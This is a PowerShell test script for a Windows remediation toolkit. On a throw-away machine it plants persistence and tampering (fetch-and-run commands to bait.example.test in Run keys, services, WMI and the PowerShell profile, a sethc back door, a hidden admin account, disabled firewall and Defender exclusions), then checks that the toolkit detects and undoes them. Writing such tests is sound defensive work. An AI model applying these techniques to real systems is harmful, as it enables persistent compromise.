#Requires -Version 5.1
<#
.SYNOPSIS
    Changed settings, back doors and bait on a THROW-AWAY Windows machine: plants
    one of each kind the toolkit can put right, then scans, previews, fixes,
    verifies, undoes, and does it once more through the window.
    Everything planted is harmless: commands point to addresses that don't exist.
#>
. (Join-Path $PSScriptRoot 'PcState.ps1')
. (Join-Path $PSScriptRoot 'UseWindow.ps1')
$defenderOff = try { -not (Get-MpComputerStatus -ErrorAction Stop).RealTimeProtectionEnabled } catch { $false }     # GitHub does that on some of its machines
Write-Host "Virus protection: $(if ($defenderOff) { 'off' } else { 'on' })"
Remove-Item $outRoot -Recurse -Force -ErrorAction SilentlyContinue
$sid = [Security.Principal.WindowsIdentity]::GetCurrent().User.Value
$hku = "Registry::HKEY_USERS\$sid"
$cv = 'SOFTWARE\Microsoft\Windows\CurrentVersion'
$set = { param($key, $name, $value, $type = 'String') if (-not (Test-Path -LiteralPath $key)) { New-Item -Path $key -Force | Out-Null }; New-ItemProperty -LiteralPath $key -Name $name -Value $value -PropertyType $type -Force | Out-Null }
$get = { param($key, $name) $k = Get-Item -LiteralPath $key -ErrorAction SilentlyContinue; if ($k) { $k.GetValue($name, $null, 'DoNotExpandEnvironmentNames') } }
# Put together here, so that this file itself isn't taken for malware
$cmd = 'ms' + 'hta.exe ht' + 'tps://bait.example.test/x'

# ---------------------------------------------------------------------------
# Plant. Each: name -> what the finding says, should it be ticked, how it looks while planted (True) and put right (False)
# ---------------------------------------------------------------------------
$plants = [ordered]@{}
$plant = { param($name, $finding, $ticked, $there, $final = $false) $plants[$name] = [pscustomobject]@{ Finding = $finding; Ticked = $ticked; There = $there; Final = $final }; Write-Host "  planted: $name" }

$hosts = "$env:SystemRoot\System32\drivers\etc\hosts"
$stop = if ($defenderOff) { 'update.microsoft.com' } else { 'www.malwarebytes.com' }      # Defender itself empties a hosts file that blocks Microsoft
[IO.File]::AppendAllText($hosts, "`r`n0.0.0.0 ads.tracker.example.com`r`n0.0.0.0 $stop`r`n203.0.113.7 www.example-bank.com # x`r`n")
& $plant 'hosts, blocked updates' "blocked in the hosts file: $([regex]::Escape($stop))" $false { [IO.File]::ReadAllText($hosts) -match "(?m)^0\.0\.0\.0 $([regex]::Escape($stop))" }
& $plant 'hosts, redirected bank' 'sends websites to another address: www\.example-bank\.com' $false { [IO.File]::ReadAllText($hosts) -match '(?m)^203\.0\.113\.7' }

& $set "$hku\$cv\Policies\System" DisableTaskMgr 1 DWord
& $plant 'Task Manager blocked' 'Task Manager is blocked' $true { (& $get "$hku\$cv\Policies\System" DisableTaskMgr) -eq 1 }
$forced = 'HKLM:\SOFTWARE\Policies\Google\Chrome\ExtensionInstallForcelist'
& $set $forced '1' 'aaaabbbbccccddddeeeeffffgggghhhh;https://clients2.google.com/service/update2/crx'
& $plant 'forced extension' 'forced to keep an extension: aaaabbbbccccddddeeeeffffgggghhhh' $false { [bool](& $get $forced '1') }

& $set "$hku\$cv\Run" 'Helper One' $cmd
& $plant 'startup entry' "Startup entry 'Helper One'" $true { (& $get "$hku\$cv\Run" 'Helper One') -eq $cmd }
& $set "HKLM:\$cv\Run" 'Helper Exp' "%SystemRoot%\System32\$cmd" ExpandString
& $plant 'startup entry with a variable' "Startup entry 'Helper Exp'" $true { (& $get "HKLM:\$cv\Run" 'Helper Exp') -eq "%SystemRoot%\System32\$cmd" -and (Get-Item "HKLM:\$cv\Run").GetValueKind('Helper Exp') -eq 'ExpandString' }
$startup = "$env:APPDATA\Microsoft\Windows\Start Menu\Programs\Startup"; New-Item -ItemType Directory $startup -Force | Out-Null
$l = (New-Object -ComObject WScript.Shell).CreateShortcut("$startup\Notes.lnk"); $l.TargetPath = "$env:SystemRoot\System32\mshta.exe"; $l.Arguments = ($cmd -split ' ')[1]; $l.Save()
& $plant 'startup folder' "Startup folder 'Notes.lnk'" $true { Test-Path "$startup\Notes.lnk" }
Register-ScheduledTask -TaskName 'Rmmtk Update' -TaskPath '\Rmmtk\' -Action (New-ScheduledTaskAction -Execute ($cmd -split ' ')[0] -Argument ($cmd -split ' ')[1]) -Trigger (New-ScheduledTaskTrigger -Daily -At '03:07') | Out-Null
& $plant 'scheduled task' 'Rmmtk Update' $true { [bool](Get-ScheduledTask -TaskName 'Rmmtk Update' -ErrorAction SilentlyContinue) }
New-Service -Name RmmtkHelper -BinaryPathName "$env:SystemRoot\System32\cmd.exe /c $cmd" -StartupType Automatic | Out-Null
& $plant 'service' 'Service added.*RmmtkHelper' $true { (Get-Service RmmtkHelper).StartType -eq 'Automatic' }

$ifeo = 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\sethc.exe'
# Virus protection ends whoever plants this one, so only where it is off
if ($defenderOff) {
    & $set $ifeo Debugger "$env:SystemRoot\System32\cmd.exe"
    & $plant 'sign-in back door' 'Starting sethc\.exe runs something else' $true { [bool](& $get $ifeo Debugger) } $true
}
$logon = 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon'; $userinit = & $get $logon Userinit
& $set $logon Userinit "$userinit C:\Users\Public\nothing-here.exe,"
& $plant 'sign-in setting' 'sign-in setting Userinit was changed' $true { (& $get $logon Userinit) -match 'nothing-here' }
$ns = 'root\subscription'
$filter = New-CimInstance -Namespace $ns -ClassName __EventFilter -Property @{ Name = 'rmmtkFilter'; EventNamespace = 'root\cimv2'; QueryLanguage = 'WQL'; Query = "SELECT * FROM __InstanceCreationEvent WITHIN 900 WHERE TargetInstance ISA 'Win32_Process' AND TargetInstance.Name = 'rmmtk-never.exe'" }
$consumer = New-CimInstance -Namespace $ns -ClassName CommandLineEventConsumer -Property @{ Name = 'rmmtkConsumer'; CommandLineTemplate = $cmd }
New-CimInstance -Namespace $ns -ClassName __FilterToConsumerBinding -Property @{ Filter = [ref]$filter; Consumer = [ref]$consumer } | Out-Null
& $plant 'WMI startup' 'Hidden WMI startup: rmmtkConsumer' $true {
    $c = @(Get-CimInstance -Namespace $ns -ClassName CommandLineEventConsumer | Where-Object Name -eq 'rmmtkConsumer').Count; $f = @(Get-CimInstance -Namespace $ns -ClassName __EventFilter | Where-Object Name -eq 'rmmtkFilter').Count
    $b = @(Get-CimInstance -Namespace $ns -ClassName __FilterToConsumerBinding | Where-Object { $_.Consumer.Name -eq 'rmmtkConsumer' }).Count
    if ($c + $f + $b -notin 0, 3) { Write-Host "  WMI is half there: $c consumer, $f filter, $b binding" }; $c + $f + $b -gt 0 }

& netsh.exe interface portproxy add v4tov4 listenport=45001 listenaddress=127.0.0.1 connectport=80 connectaddress=203.0.113.5 | Out-Null
& $plant 'port forwarding' 'Port forwarding: 127\.0\.0\.1/45001' $false { "$(& netsh.exe interface portproxy show all)" -match '45001' }
$pw = (New-Object Net.NetworkCredential('', ('Aa1!' + [guid]::NewGuid().ToString('N')))).SecurePassword
New-LocalUser rmmtk-hidden -Password $pw | Out-Null; Add-LocalGroupMember -SID 'S-1-5-32-544' -Member rmmtk-hidden
& $set 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon\SpecialAccounts\UserList' 'rmmtk-hidden' 0 DWord
# Accounts with the names that Codex and Odoo use: believed, unless one is an administrator
foreach ($n in 'CodexSandboxOnline', 'openpgsvc') { New-LocalUser $n -Password $pw | Out-Null; & $set 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon\SpecialAccounts\UserList' $n 0 DWord }
Add-LocalGroupMember -SID 'S-1-5-32-544' -Member openpgsvc
& $plant 'hidden account' 'hidden from the sign-in screen: rmmtk-hidden' $false { (Get-LocalUser rmmtk-hidden).Enabled }

# Works as before as long as the first server answers
$nic = Get-NetRoute -DestinationPrefix '0.0.0.0/0' | Sort-Object { $_.RouteMetric + $_.InterfaceMetric } | Select-Object -First 1
$dns = @((Get-DnsClientServerAddress -InterfaceIndex $nic.InterfaceIndex -AddressFamily IPv4).ServerAddresses); $guid = (Get-NetAdapter -InterfaceIndex $nic.InterfaceIndex).InterfaceGuid
$nicKey = "HKLM:\SYSTEM\CurrentControlSet\Services\Tcpip\Parameters\Interfaces\$guid"; $byHand = [string](& $get $nicKey NameServer)
Set-DnsClientServerAddress -InterfaceIndex $nic.InterfaceIndex -ServerAddresses ($dns + '203.0.113.53')
& $plant 'DNS server' 'asks an unusual DNS server: .*203\.0\.113\.53' $false { "$(& $get $nicKey NameServer)" -match '203\.0\.113\.53' }
Set-NetFirewallProfile -Name Public -Enabled False
& $plant 'firewall' 'Windows Firewall is off on public networks' $false { "$((Get-NetFirewallProfile -Name Public).Enabled)" -eq 'False' }
& $set 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer' SmartScreenEnabled Off
& $plant 'SmartScreen' 'SmartScreen is off' $false { (& $get 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer' SmartScreenEnabled) -eq 'Off' }
$exclude = 'C:\Users\Public\rmmtk-ex'
$answers = try { Add-MpPreference -ExclusionPath $exclude -ErrorAction Stop; Start-Sleep 2; @((Get-MpPreference -ErrorAction Stop).ExclusionPath) -contains $exclude } catch { $false }
if ($answers) {
    & $plant 'Defender exclusion' 'told to ignore: C:\\Users\\Public\\rmmtk-ex' $false { $null -ne (& $get 'HKLM:\SOFTWARE\Microsoft\Windows Defender\Exclusions\Paths' $exclude) }
} else { Write-Host '  Defender does not answer here, its exclusion is left out' }

$hide = "$env:PUBLIC\HideUL_x64.exe"; 'x' | Set-Content $hide; (Get-Item $hide).Attributes = 'Hidden'
& $plant 'hiding tool' 'hides programs from the uninstall list.*HideUL_x64' $true { Test-Path $hide }
$bait = "$env:USERPROFILE\Downloads\Invitation_Card.pdf.exe"; New-Item -ItemType Directory (Split-Path $bait) -Force | Out-Null; Copy-Item "$env:SystemRoot\System32\PING.EXE" $bait
(Get-Item $bait).CreationTime = (Get-Date).AddMinutes(-30)
Set-Content -LiteralPath $bait -Stream Zone.Identifier -Value '[ZoneTransfer]', 'ZoneId=3', 'HostUrl=https://bait.example.test/card?id=1'
& $plant 'bait download' 'Invitation_Card\.pdf\.exe: pretends to be a document' $true { Test-Path $bait }

# Hidden places from which Windows starts something
$hidden = { param($name, $key, $value, $text, $finding, $ticked, $type = 'String') & $set $key $value $text $type; & $plant $name $finding $ticked ([scriptblock]::Create("(& `$get '$key' '$value') -eq '$text'")) }
& $hidden 'sign-in script' "$hku\Environment" 'UserInitMprLogonScript' $cmd 'Hidden start, sign-in script: mshta' $true
& $hidden 'start when a program ends' 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\SilentProcessExit\rmmtk.exe' 'MonitorProcess' $cmd 'Hidden start, when another program ends: mshta' $true
& $hidden 'start with the command prompt' 'HKLM:\SOFTWARE\Microsoft\Command Processor' 'AutoRun' 'rem rmmtk' 'Hidden start, with every command prompt: rem rmmtk' $false
& $hidden 'loaded into every program' 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Windows' 'AppInit_DLLs' 'C:\Users\Public\rmmtk-none.dll' 'Hidden start, loaded into every program: C:\\Users\\Public\\rmmtk-none' $false
& $hidden 'start with remote desktop' 'HKLM:\SYSTEM\CurrentControlSet\Control\Terminal Server\Wds\rdpwd' 'StartupPrograms' 'rdpclip,rmmtk' 'Hidden start, with every remote desktop session: rmmtk' $false
$psProfile = "$env:USERPROFILE\Documents\WindowsPowerShell\profile.ps1"; New-Item -ItemType Directory (Split-Path $psProfile) -Force | Out-Null
Set-Content $psProfile 'Set-Alias ll ls', ('ir' + 'm https://bait.example.test/p | ie' + 'x')
& $plant 'PowerShell profile' 'Hidden start, whenever PowerShell starts: irm' $false { Test-Path $psProfile }

$rule = 'HKLM:\SOFTWARE\Policies\Microsoft\Windows\Safer\CodeIdentifiers\0\Paths\{A0B1C2D3-0000-4000-8000-00000000BBBB}'
& $set $rule 'ItemData' 'C:\rmmtk-none\adwcleaner.exe'
& $plant 'rule against cleaning tools' 'Rules keep these from starting: C:\\rmmtk-none\\adwcleaner' $false { [bool](& $get $rule 'ItemData') }

# Drivers: harmless ones of Windows itself, put on the toolkit's list for this test. Not loaded, and never as a real attack driver.
$drvList = Join-Path $root 'config\bad-drivers.txt'; $drvDir = "$env:ProgramData\rmmtk-drv"; New-Item -ItemType Directory $drvDir -Force | Out-Null
Import-Module (Join-Path $root 'lib\RMMToolkit.Drivers.psm1') -DisableNameChecking
foreach ($x in @('m', 'null.sys', "$drvDir\helper.sys"), @('v', 'beep.sys', "$env:PUBLIC\fan.sys")) {
    # One letter of the text at its start is changed, so that Windows' own copy is not on the list as well
    $b = [IO.File]::ReadAllBytes("$env:SystemRoot\System32\drivers\$($x[1])"); $b[0x50] = $b[0x50] -bxor 1; [IO.File]::WriteAllBytes($x[2], $b)
    [IO.File]::AppendAllText($drvList, "$($x[0])`trmmtk-$($x[1])`tTest`t00000000-0000-0000-0000-000000000000`t$(@(Get-DriverPrints $x[2])[1])`n")
}
& sc.exe create rmmtkdrv type= kernel start= demand binPath= "$drvDir\helper.sys" | Out-Null
$drvStart = { (Get-ItemProperty 'HKLM:\SYSTEM\CurrentControlSet\Services\rmmtkdrv').Start }
& $plant 'attack driver' "Malicious driver: rmmtk-null\.sys \(Test\)" $true { (& $drvStart) -eq 3 }
& $plant 'attack driver, its file' 'Malicious driver, only the file: rmmtk-null\.sys' $true { Test-Path "$drvDir\helper.sys" }
& $plant 'driver with a hole, only a file' 'Driver with a known hole, only the file: rmmtk-beep\.sys' $false { Test-Path "$env:PUBLIC\fan.sys" }
& $set 'HKLM:\SYSTEM\CurrentControlSet\Control\CI\Config' VulnerableDriverBlocklistEnable 0 DWord
& $plant 'driver blocklist off' 'no longer refuses dangerous drivers' $false { (& $get 'HKLM:\SYSTEM\CurrentControlSet\Control\CI\Config' VulnerableDriverBlocklistEnable) -eq 0 }

# What the SCKit worm leaves behind
$wormTask = 'TrapWatch'; $wormDir = "$env:ProgramData\RelayTrap"; New-Item -ItemType Directory $wormDir -Force | Out-Null; 'x' | Set-Content "$wormDir\note.txt"
Register-ScheduledTask -TaskName $wormTask -Action (New-ScheduledTaskAction -Execute 'cmd.exe' -Argument '/c rem') -Trigger (New-ScheduledTaskTrigger -Daily -At '03:07') | Out-Null
& $plant 'worm: task' 'Part of the SCKit worm.*TrapWatch' $true { [bool](Get-ScheduledTask -TaskName $wormTask -ErrorAction SilentlyContinue) }
& $set "HKLM:\$cv\Run" 'RelayTrapLiteAlert' 'cmd.exe /c rem'
& $plant 'worm: startup entry' 'Part of the SCKit worm.*RelayTrapLiteAlert' $true { [bool](& $get "HKLM:\$cv\Run" 'RelayTrapLiteAlert') }
& $plant 'worm: folder' 'Part of the SCKit worm.*folder C:\\ProgramData\\RelayTrap' $true { Test-Path "$wormDir\note.txt" }

# Managed by a stranger's server. Only reported, but it must not explain away everything else on this list.
$enrolled = 'HKLM:\SOFTWARE\Microsoft\Enrollments\{A0B1C2D3-0000-4000-8000-00000000AAAA}'
& $set $enrolled 'ProviderID' 'Rmmtk'; & $set $enrolled 'UPN' 'pat@bait.example.test'; & $set $enrolled 'DiscoveryServiceFullURL' 'https://abc-api.bait.example.test/EnrollmentServer/Discovery.svc'

# Pasted into the Run box, newest entry
$mru = "$hku\$cv\Explorer\RunMRU"
& $set $mru a "$(Get-Content (Join-Path $PSScriptRoot 'samples\clickfix-command.txt') -TotalCount 1)\1"; & $set $mru b 'notepad\1'; & $set $mru MRUList 'ab'

# Browser profiles: an extension loaded from a folder, a site that may send notifications, an unsigned Firefox extension
$chrome = "$env:LOCALAPPDATA\Google\Chrome\User Data\Default"; $ff = "$env:APPDATA\Mozilla\Firefox\Profiles\abc.default-release"; $extDir = 'C:\Users\Public\rmmtk-ext'
New-Item -ItemType Directory $chrome, $ff, "$extDir\_locales\en" -Force | Out-Null
Copy-Item (Join-Path $PSScriptRoot 'samples\chrome-preferences.json') "$chrome\Secure Preferences"; Copy-Item (Join-Path $PSScriptRoot 'samples\firefox-extensions.json') "$ff\extensions.json"
'{"name":"__MSG_title__","version":"1","manifest_version":3,"default_locale":"en"}' | Set-Content "$extDir\manifest.json"; '{"title":{"message":"Search Helper"}}' | Set-Content "$extDir\_locales\en\messages.json"
& $plant 'extension from a folder' 'Chrome extension from outside the store: Search Helper' $false { Test-Path "$extDir\manifest.json" }
$prefs = "$chrome\Preferences"
[IO.File]::WriteAllText($prefs, ('{"account":{"name":"J' + [char]0xF6 + 'rg \\ \"x\" {"},"profile":{"content_settings":{"exceptions":{"geolocation":{"https://pop.example.test:443,*":{"setting":1}},"notifications":{"https://mail.google.com:443,*":{"last_modified":"5","setting":1},"https://pop.example.test:443,*":{"last_modified":"13442693423014008","setting":1}}}}},"zoom":1.50}'), (New-Object Text.UTF8Encoding $false))
$prefsBefore = (Get-FileHash $prefs).Hash
& $plant 'site with notifications' 'lets this site send notifications: https://pop\.example\.test' $true { [IO.File]::ReadAllText($prefs) -match '"notifications":.*"https://pop\.example\.test:443,\*":\{"last_modified":"13442693423014008","setting":1\}' }
& $plant 'sites may ask' 'lets every site ask to send notifications' $true { [IO.File]::ReadAllText($prefs) -notmatch '"default_content_setting_values":\{"notifications":2\}' }

# A user who isn't signed in
$otherSid = ''
try {
    New-LocalUser rmmtk-away -Password $pw -ErrorAction Stop | Out-Null
    Start-Process cmd.exe -ArgumentList '/c exit' -Credential (New-Object Management.Automation.PSCredential('rmmtk-away', $pw)) -LoadUserProfile -WorkingDirectory $env:SystemRoot -Wait -WindowStyle Hidden
    $otherSid = (Get-LocalUser rmmtk-away).SID.Value; $otherHive = "$((Get-ItemProperty "HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\ProfileList\$otherSid").ProfileImagePath)\NTUSER.DAT"
    for ($i = 0; $i -lt 20 -and (Test-Path "Registry::HKEY_USERS\$otherSid"); $i++) { Start-Sleep -Milliseconds 500 }
    & reg.exe load HKU\rmmtk-plant $otherHive | Out-Null
    & reg.exe add "HKU\rmmtk-plant\$cv\Internet Settings" /v ProxyEnable /t REG_DWORD /d 1 /f | Out-Null
    & reg.exe add "HKU\rmmtk-plant\$cv\Internet Settings" /v ProxyServer /d '203.0.113.9:8080' /f | Out-Null
    [GC]::Collect(); & reg.exe unload HKU\rmmtk-plant | Out-Null
    & $plant 'proxy of a user who is not signed in' 'goes through a proxy: 203\.0\.113\.9:8080' $false {
        & reg.exe load HKU\rmmtk-look $otherHive *> $null; if ($LASTEXITCODE) { throw 'the registry of the other user is still open' }
        $t = "$(& reg.exe query "HKU\rmmtk-look\$cv\Internet Settings" /v ProxyEnable)"; & reg.exe unload HKU\rmmtk-look *> $null; $t -match '0x1\b' }
} catch { Write-Host "  second user: $($_.Exception.Message)" }

$state = { param([bool]$Want, [switch]$Undone) foreach ($n in $plants.Keys) { if ($Undone -and $plants[$n].Final) { continue }; $is = try { [bool](& $plants[$n].There) } catch { Write-Host "  ${n}: $($_.Exception.Message)"; -not $Want }; if ($is -ne $Want) { Write-Host "  $n is $(if ($is) { 'there' } else { 'gone' })"; "$n" } } }
$log = { param($run) $run.Text | Where-Object { $_ -match '\[(ERROR|WARN|ACTION|OK) *\]|FullyQ|FAILED|^At |cannot' } | ForEach-Object { Write-Host "  $_" } }
Check (-not @(& $state $true)) "planted $($plants.Count) things"

# ---------------------------------------------------------------------------
# Scan
# ---------------------------------------------------------------------------
$t = Invoke-Toolkit 'RMM-Triage.ps1' '-IncludeBrowser'
$t.Text | Where-Object { $_ -match 'Read in|FullyQ|^At |not |cannot' } | Select-Object -First 40 | ForEach-Object { Write-Host "  $_" }
Check ($t.Errors -eq 0 -and $t.Exit -eq 2) "scan: no PowerShell errors, exit $($t.Exit)"
$ids = [ordered]@{}
foreach ($n in $plants.Keys) {
    $f = @($t.Result.Findings | Where-Object { $_.Title -match $plants[$n].Finding -and $_.Fix })[0]
    if ($f) { $ids[$n] = $f.Fix.Id }
    Check ([bool]$f -and $f.Fix.On -eq $plants[$n].Ticked) "scan: $n $(if ($f) { "[$($f.Severity)] $($f.Title) -> $($f.Fix.Text)$(if ($f.Fix.On) { ', ticked' })" } else { 'NOT FOUND' })"
}
$own = @($t.Result.Findings | Where-Object { $_.Title -match 'CodexSandboxOnline|openpgsvc' } | ForEach-Object { "$($_.Severity) $($_.Title -replace ' \d{4}-\d\d-\d\d \d\d:\d\d', '')" } | Sort-Object); $own | ForEach-Object { Write-Host "  $_" }
Check ($own -contains 'Info Account of a program, hidden from the sign-in screen: CodexSandboxOnline' -and $own -contains 'High Account hidden from the sign-in screen: openpgsvc' -and -not @($own | Where-Object { $_ -match '^(High|Medium).*Codex' }).Count) 'scan: a program''s own hidden account is only mentioned, but not one that is an administrator'
$m = @($t.Result.Findings | Where-Object { $_.Category -eq 'Device management' }); $m | ForEach-Object { Write-Host "  $($_.Severity) $($_.Title) | $($_.Detail)" }
Check ($m.Count -eq 1 -and $m[0].Severity -eq 'High' -and $m[0].Title -match 'abc-api\.bait\.example\.test \(pat@bait\.example\.test\)') 'scan: an unknown server manages this PC'
Remove-Item $enrolled -Recurse -Force
$worm = @($t.Result.Findings | Where-Object { $_.Category -eq 'Known attack' -and $_.Title -like 'Traces of*' })
Check ($worm.Count -eq 1 -and $worm[0].Title -match 'SCKit.*are on this PC' -and $worm[0].Detail -match 'Do not clean this PC through a ScreenConnect session') "scan: names the attack and says what to look out for ($($worm[0].Title))"
Check ($t.Result.NextStep -match '^This PC has the SCKit worm.*not through a ScreenConnect session.*An unknown server manages this PC') "scan: the warnings come first ($($t.Result.NextStep))"
Check (@($t.Result.Findings | Where-Object { $_.Title -match 'TrapWatch|RelayTrapLiteAlert' }).Count -eq 2) 'scan: lists each part of the attack once'
$typed = @($t.Result.Findings | Where-Object { $_.Category -eq 'Typed command' })
Check ($typed.Count -eq 1 -and $typed[0].Severity -eq 'High' -and $typed[0].Title -match 'Run box \d{4}-') "scan: pasted command found, with its time ($(@($typed | ForEach-Object { $_.Title }) -join ' / '))"
Check (@($t.Result.Findings | Where-Object { $_.Title -match 'ads\.tracker' }).Count -eq 0 -and @($t.Result.Findings | Where-Object { $_.Title -match 'hosts file blocks 1 other site' }).Count -eq 1) 'scan: ad blocker lines are only mentioned'
$web = @($t.Result.Findings | Where-Object { $_.Category -eq 'Browser' } | ForEach-Object { "$($_.Severity) $($_.Title)" }); $web | ForEach-Object { Write-Host "  $_" }
Check ("$web" -match 'Medium Chrome extension from outside the store: Search Helper' -and "$web" -match 'Medium Firefox extension from outside the store: PDF Helper' -and "$web" -match 'notifications: https://alerts\.example\.test') 'scan: browser extensions and notifications'
$t.Result.Story | ForEach-Object { Write-Host "  STORY $_" }
Check ("$($t.Result.Story)" -match 'Invitation_Card\.pdf\.exe was downloaded from bait\.example\.test' -and "$($t.Result.Story)" -match 'suspicious command was entered in the Run box') 'scan: tells how it started'
$extra = @($t.Result.Findings | Where-Object { $_.Fix -and $_.Fix.On -and $_.Fix.Kind -ne 'Defender' -and @($ids.Values) -notcontains $_.Fix.Id })
Check ($extra.Count -eq 0) "scan: nothing else is ticked ($(@($extra | ForEach-Object { $_.Title }) -join ' / '))"
Check (-not @(& $state $true)) 'scan: changed nothing'

# ---------------------------------------------------------------------------
# Preview, fix, verify
# ---------------------------------------------------------------------------
$all = @($ids.Values) -join ','
$p = Invoke-Toolkit 'RMM-Fix.ps1' "-Id $all -WhatIf"; & $log $p
Check ($p.Exit -eq 0 -and $p.Errors -eq 0 -and $p.Result.DryRun -and @($p.Result.Findings | Where-Object Category -eq 'Will do').Count -eq $ids.Count) "preview: one step each ($(@($p.Result.Findings | Where-Object Category -eq 'Will do').Count) of $($ids.Count))"
Check (-not @(& $state $true)) 'preview: changed nothing'

$hostsBefore = [IO.File]::ReadAllText($hosts)
# Another program made a restore point just before: Windows then silently skips the next one for a day
$client = (Get-CimInstance Win32_OperatingSystem).ProductType -eq 1
$points = { @(Get-CimInstance -Namespace root\default -ClassName SystemRestore -ErrorAction SilentlyContinue | Where-Object { $_.Description -like 'RMM Toolkit*' }).Count }
$often = { (Get-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\SystemRestore' -ErrorAction SilentlyContinue).SystemRestorePointCreationFrequency }
if ($client) { Enable-ComputerRestore -Drive "$env:SystemDrive\"; Checkpoint-Computer -Description 'Another program' -RestorePointType MODIFY_SETTINGS; $oftenBefore = "$(& $often)" }
$c = $firstFix = Invoke-Toolkit 'RMM-Fix.ps1' "-Id $all -Force"; $c.Text | ForEach-Object { Write-Host "  $_" }
Check ($c.Exit -eq 0 -and $c.Errors -eq 0) 'fix: clean result'
Check (-not @(& $state $false)) 'fix: everything is put right'
Check ((& $get $logon Userinit) -match '^[A-Z]:\\Windows\\system32\\userinit\.exe,$') "fix: Windows' own sign-in value ($(& $get $logon Userinit))"
Check ([IO.File]::ReadAllText($hosts) -match 'ads\.tracker\.example\.com') 'fix: other lines of the hosts file stay'
Check ((Get-LocalUser rmmtk-hidden -ErrorAction SilentlyContinue) -and (Get-Service RmmtkHelper -ErrorAction SilentlyContinue)) 'fix: account and service are only switched off'
$now = [IO.File]::ReadAllText($prefs)
Check ($now -match '"geolocation":\{"https://pop\.example\.test:443,\*":\{"setting":1\}' -and $now -match 'mail\.google\.com:443,\*":\{"last_modified":"5","setting":1' -and $now -match 'pop\.example\.test:443,\*":\{"last_modified":"13442693423014008","setting":2' -and $now -match '"zoom":1\.50') 'fix: the site is blocked, the rest of the browser''s settings is untouched'
Check ([bool](Resolve-DnsName github.com -ErrorAction SilentlyContinue)) 'fix: names still resolve'
$undoDir = "$($c.Dir)\evidence\undo"
$rights = @((Get-Acl $undoDir).Access | ForEach-Object { $_.IdentityReference.Translate([Security.Principal.SecurityIdentifier]).Value } | Select-Object -Unique)
Check (-not @($rights | Where-Object { $_ -notin 'S-1-5-32-544', 'S-1-5-18' }).Count -and (Test-Path "$undoDir\undo.json")) "fix: undo folder is for administrators only ($($rights -join ', '))"
$v = Invoke-Toolkit 'RMM-Fix.ps1' '-VerifyOnly'; & $log $v
Check ($v.Exit -eq 0 -and $v.Result.Verdict -eq 'Green' -and @($v.Result.Targets).Count -eq $ids.Count) 'verify: all still fixed'

# ---------------------------------------------------------------------------
# Undo
# ---------------------------------------------------------------------------
$u = Invoke-Toolkit 'RMM-Fix.ps1' '-Undo -WhatIf'
Check ($u.Exit -eq 0 -and -not @(& $state $false)) 'undo preview: changed nothing'
$u = Invoke-Toolkit 'RMM-Fix.ps1' '-Undo -Force'; $u.Text | ForEach-Object { Write-Host "  $_" }
$final = @($plants.Values | Where-Object Final).Count
Check ($u.Exit -eq 0 -and $u.Errors -eq 0 -and @($u.Result.Targets).Count -eq $ids.Count - $final) 'undo: clean result'
Check (-not @(& $state $true -Undone)) 'undo: everything is as it was'
Check (-not @($plants.Values | Where-Object { $_.Final -and (& $_.There) }).Count) 'undo: the sign-in back door stays closed'
Check ((@([IO.File]::ReadAllLines($hosts) | Where-Object { $_ } | Sort-Object) -join "`n") -eq (@($hostsBefore -split '\r?\n' | Where-Object { $_ } | Sort-Object) -join "`n")) 'undo: hosts file has every line again'
$back = (Get-ScheduledTask 'Rmmtk Update').Triggers[0].StartBoundary
Check ($back -match 'T03:07') "undo: the task keeps its schedule ($back)"
Check ((Get-Item $hide -Force).Attributes -match 'Hidden' -and (Get-Item $bait).CreationTime -lt (Get-Date).AddMinutes(-25)) 'undo: files keep their dates and are hidden again if they were'
Check ((Get-FileHash $prefs).Hash -eq $prefsBefore) 'undo: the browser''s settings are the same to the last byte'
$u = Invoke-Toolkit 'RMM-Fix.ps1' '-Undo -Force'
Check ($u.Exit -eq 14) 'undo: only once'
$v = Invoke-Toolkit 'RMM-Fix.ps1' "-VerifyOnly -Id $all"
Check ($v.Exit -eq 1 -and @($v.Result.Findings | Where-Object Category -eq 'Remaining').Count -eq $ids.Count - $final) "verify: notices that they are back ($(@($v.Result.Findings | Where-Object Category -eq 'Remaining').Count) of $($ids.Count - $final))"

# ---------------------------------------------------------------------------
# Restore point: only Windows for PCs has it
# ---------------------------------------------------------------------------
$said = @($firstFix.Text | Where-Object { $_ -match '\] Restore point \|' })
if (-not $client) { Check (-not $said) 'restore point: a server has none, and nothing is said about it' }
else {
    Check ($said.Count -eq 1 -and "$said" -match 'cleanup \| Saved' -and (& $points) -eq 1) "restore point: saved, although another program made one just before ($($said -replace '^.*Restore point \| '))"
    Check ("$(& $often)" -eq $oftenBefore) 'restore point: how often Windows makes one is as before'
    $x = Invoke-Toolkit 'RMM-Fix.ps1' "-Id $($ids['Task Manager blocked']) -Force"
    Check ("$($x.Text)" -match 'is there already' -and (& $points) -eq 1) 'restore point: only one per job'
    $u = Invoke-Toolkit 'RMM-Fix.ps1' "-Undo -Id $($ids['Task Manager blocked']) -Force"; Check ($u.Exit -eq 0) 'restore point: as it was before this part'
}

# ---------------------------------------------------------------------------
# Things that must not work
# ---------------------------------------------------------------------------
$x = Invoke-Toolkit 'RMM-Fix.ps1' '-Id fix:000000000000,notanid -Force'; & $log $x
Check ($x.Exit -eq 0 -and "$($x.Text)" -match 'changed since the scan' -and -not @(& $state $true -Undone)) 'an id that fits nothing changes nothing'
# The browser is open: it would write its settings over the change
$lock = New-Object IO.FileStream("$env:LOCALAPPDATA\Google\Chrome\User Data\lockfile", [IO.FileMode]::Create, [IO.FileAccess]::Write, [IO.FileShare]::Read)
$x = Invoke-Toolkit 'RMM-Fix.ps1' "-Id $($ids['site with notifications']) -Force"; & $log $x; $lock.Dispose()
Check ("$($x.Text)" -match 'left alone: Chrome is open' -and -not @(& $state $true -Undone)) 'an open browser is left alone, and it says so'
# Somebody rewrites the scan's report to have a file deleted that the scan never named
